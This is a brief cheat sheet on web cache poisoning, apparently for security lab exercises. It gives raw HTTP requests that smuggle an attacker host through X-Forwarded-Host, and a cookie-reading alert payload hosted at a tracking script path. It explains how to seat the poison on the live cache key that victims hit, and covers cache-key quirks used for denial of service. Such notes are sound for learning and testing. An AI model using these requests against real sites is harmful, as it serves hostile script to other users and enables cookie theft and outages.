# Web Cache Poisoning

Get an unkeyed input reflected into a cached response. Work in Repeater; always keep a
cache-buster (`?cb=1`, change per test) so you never poison yourself.

## Probe

1. Response headers → confirm caching: `X-Cache: hit/miss`, `Age`, `Vary`.
2. **Param Miner → Guess headers** to find an unkeyed header reflected in the body:
   ```
   X-Forwarded-Host / X-Host / X-Forwarded-Scheme / X-Forwarded-For
   ```

Branch:
```
reflected in resource URL        → (1)
only exploitable via keyed param → (2)
no reflection, changes response  → (3)
```

## (1) Basic reflected
```
GET /?cb=1 HTTP/1.1
X-Forwarded-Host: EXPLOIT-SERVER
```
Send until `X-Cache: hit`. Host payload at the matching path (`/resources/js/tracking.js` →
`alert(document.cookie)`). Drop `cb` to seat it on the live key.

## (2) Keyed-input chain
Reflected header reaches the sink only with a specific keyed param. Poison with that exact
value (victim must hit the same key):
```
GET /?cb=1&keyed=PAYLOAD HTTP/1.1
X-Forwarded-Host: EXPLOIT-SERVER
```

## (3) Cache-key quirks / DoS
Fat GET (body overrides query), unkeyed `Host`/port → cache an error page, key
normalisation (case, encoded delimiters) → poison the key victims hit.
